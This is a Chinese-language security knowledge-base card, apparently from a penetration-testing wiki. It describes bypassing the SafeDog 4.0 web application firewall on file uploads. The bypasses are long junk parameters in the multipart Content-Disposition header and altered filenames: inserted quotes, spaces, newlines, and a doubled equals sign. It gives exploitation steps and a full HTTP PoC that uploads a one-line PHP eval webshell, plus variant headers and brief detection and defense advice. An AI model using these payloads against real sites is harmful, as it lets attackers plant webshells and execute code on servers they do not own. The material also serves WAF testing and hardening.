---
id: web-generic-file-upload-safedog4-content-disposition-junk-padding-waf-bypass
title: 安全狗 4.0 文件上传绕过：Content-Disposition 超长垃圾参数填充使 WAF 取不到 filename
type: scenario
domain: web
path: web/generic/file-upload
technique: safedog4-multipart-content-disposition-padding-waf-bypass
tags:
- web
- file-upload
- waf-bypass
- safedog
- multipart
- content-disposition
- parser-differential
- php
- apache
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: 安全狗 4.0（原文明确标注的测试版本；3.0 时代的部分手法在 4.0 已失效）
verification:
  verified_by: verifier-V919
  verified_at: '2026-11-17T18:41:47+08:00'
  notes: '已对照原文全文与 25 张图逐张核对：Content-Disposition 内超长 cccc 垃圾参数填充绕过（图04，响应 Upload: shell1.php/Stored in: upload/shell1.php）、filename 内插空格/单引号/双引号（图09-11）、filename= 与值间换行（图14）与文件名内插 0x0a（图16、hex 图15）、filename== 与 filename===（图23-24）均与卡一致；字面 %00 只过 WAF、落盘名保留 %00（图25）卡已正确注明。测试环境 Apache 2.4.23 (Win32) + PHP 5.4.45 来自响应头截图，卡未虚构。失效对照（去 form-data、参数污染、大小写、额外 Content-Type/Content-Length、重复 filename）与图17-22 一致。dedup 相对 safeline/php-rfc1867/换行/空字节卡均为 related 非同链，dedup_review 成立；dup-scan 未涉及。未验证点：PoC 未复跑；双引号文件名在 Windows 的落盘仅凭响应回显、脚本未校验 move_uploaded_file 返回值。'
url: /docs/web/generic/file-upload/web-generic-file-upload-safedog4-content-disposition-junk-padding-waf-bypass/
draft: false
kb_aliases:
- 安全狗上传绕过
- SafeDog 4.0 文件上传
- Content-Disposition 长度绕过
- 垃圾参数填充绕 WAF 上传
- filename 干扰符绕过
- filename 多等号绕过
---

## 一句话结论

安全狗 4.0 前置的上传点里，在 multipart 的 `Content-Disposition` 头中、`filename=` 之前塞入一段很长的垃圾参数值（数百个 `c` 之类的字符），可让其基于正则/filename 提取的检测失配而放行；后端 Apache+PHP 忽略未知参数，仍按 `filename="shell.php"` 用原名落盘到 Web 目录。同环境下在 filename 值内插入空格/单引号/双引号、在 `filename=` 与值之间或文件名内部插入换行（0x0a）、把 `filename=` 改成 `filename==`，也能过检并落盘。

## 原理

WAF 与后端各有一套 multipart 解析实现：

- WAF 侧通常按正则或按行解析 `Content-Disposition`，先提取 `filename` 再判后缀/关键字。安全狗 4.0 对该字段的长度与结构校验不准确——头里出现超长的未知参数值后，其 filename 提取或后缀匹配失败，从而把请求判为无害；
- 后端侧（Apache/PHP 的 rfc1867 解析）只认 `name`/`filename` 参数，未知参数直接忽略，`multipart/form-data; boundary=...` 与裸换行等畸形结构也能容忍，最终仍以 `$_FILES['file']['name']` = 原始文件名保存；
- 两种解析结果不一致（WAF 看不到或看错文件名，后端看到 `shell.php`）即产生绕过空间。

同一解析差异可以推广到文件名本身：WAF 对 `shell.php` 关键字或后缀做正则匹配时，文件名中间插入空格/单引号/双引号会让匹配失配，而文件系统接受这些字符且扩展名仍是 `.php`；`filename=` 与值之间、或文件名内部插入裸换行（0x0a）会让按行解析的 WAF 截断/失配，后端归一化后仍还原出可执行文件名；`filename==`（多一个等号）让 WAF 与 PHP 对引号-值的解析出现分歧，PHP 取到的仍是 `shell.php`。

边界与注意：

- 字面文本 `%00` 只能让 WAF 放行；PHP 不会把 multipart 头里的字面 `%00` 当作空字节，落盘名会保留 `%00`（形如 `shell1.php%00`），不能直接当 `.php` 执行。真正的空字节截断必须发送原始 0x00 字节，见关联卡。
- 双引号在 Windows 文件系统中是非法字符，`sh"ell.php` 能否落盘取决于平台/中间件；空格与单引号更稳妥。
- 文章测试环境为 Apache 2.4.23 + PHP 5.4.45，上传点只校验 `$_FILES['file']['type']` 为图片 MIME，落盘保留原始文件名；换其他 WAF 版本/后端需重新验证。

## 触发条件

- 上传点前置安全狗 4.0（或同类的正则/filename 提取型软 WAF），且未开启严格规范化；
- multipart/form-data 上传，后端用客户端原始文件名落盘（`move_uploaded_file` 到 Web 可访问目录），脚本后缀可解析；
- 攻击者可直接改包（Burp 等），不受前端 accept 限制；
- 文件内容/类型检测宽松（示例站点只校验 `Content-Type` 为 `image/gif` 等）。

## 利用步骤

1. 先正常上传 `shell.php`，确认被安全狗拦截（返回其拦截页）；
2. 把 `Content-Type` 改成 `image/gif` 等允许的图片类型；
3. 主手法：在 `Content-Disposition: form-data; name="file";` 之后插入超长垃圾参数（如 `cccc cccc ...` 数百字节），再跟 `filename="shell.php"`，发送后观察响应是否出现 `Stored in: upload/shell.php`；
4. 若仍被拦，按顺序尝试 filename 扰动变体：值内插空格（`sh ell.php`）、单引号（`sh'ell.php`）、`filename=` 与值之间换行、文件名内插 0x0a（`s\nhell.php`）、`filename=="shell.php"`；
5. 访问落盘文件确认 `.php` 被解析执行。

## PoC

超长垃圾参数填充（核心载荷，`c` 段长度按目标调整，数百字节起步）：

```http
POST /upload.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----404011351433

------404011351433
Content-Disposition: form-data; name="file"; cccccccccccccccccccccccccccccccccccccccc
cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc
cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc
cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc
cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc;
filename="shell.php"
Content-Type: image/gif

<?php @eval($_POST[1]); ?>
------404011351433--
```

响应：`Upload: shell1.php ... Stored in: upload/shell1.php`（过检并落盘）。

filename 扰动变体（均在同一安全狗 4.0 环境过检）：

```http
Content-Disposition: form-data; name="file"; filename="sh ell.php"
Content-Disposition: form-data; name="file"; filename="sh'ell.php"
Content-Disposition: form-data; name="file"; filename=
"shell.php"
Content-Disposition: form-data; name="file"; filename="s
hell.php"
Content-Disposition: form-data; name="file"; filename=="shell.php"
```

其中换行变体在 Burp 中需使用真实换行/0x0a 字节；`filename==` 为多一个等号。

## 变体与关联

- 同类「WAF 与后端 multipart 解析差异」：`web-generic-file-upload-safeline-multipart-filename-parser-differential`（雷池 3.13.2 的 `filename==`、引号前空格、重复 file part）、`web-generic-file-upload-php-content-disposition-parser-differential-waf-bypass`（PHP rfc1867 引号/分号/重复 filename 解析）、`web-generic-file-upload-dotnet-multipart-parser-differential-waf-bypass`（.NET 垃圾前缀 filename）；本卡的新增点是 Content-Disposition 头内的超长垃圾参数值填充，且验证对象为安全狗 4.0。
- filename 换行：`web-generic-file-upload-filename-newline-chunked-suffix-waf-bypass`（换行+chunked 隐去后缀）。
- 空字节：`web-generic-file-upload-php-multipart-filename-null-byte-truncation-waf-bypass`（必须发送原始 0x00，字面 `%00` 不算）。
- 失效对照（4.0 已修，遇到别浪费时间）：去掉双引号、追加多个 filename 参数（后端取最后一个但 WAF 全查）、空 filename 前缀（`filename= ; filename="shell.php"`）、去掉 `form-data`、Content-Disposition 参数污染、大小写混淆（`ContEnt-DisposiTiOn`）、额外 Content-Type/Content-Length 头。这些在 3.0 时代部分可用。
- 通用思路：大小写转换、干扰字符污染、字符编码、拼凑法、换行符，同样适用于 SQL 注入等其他 WAF 绕过。

## 检测与防御

- 检测：multipart 的 Content-Disposition 头异常长或含未知参数值；filename 含空格/引号/控制字符/更多等号；请求与落盘文件名不一致；上传目录出现新增脚本文件。
- 防御：WAF 侧先把 Content-Disposition 规范化（统一解析参数、剥离控制字符、限制头长度与参数个数）再判后缀，并对超长/畸形头直接拒绝；后端拒绝含控制字符/多余引号的 filename，使用服务端随机名+白名单后缀；上传目录禁止脚本执行（独立域名/对象存储）。
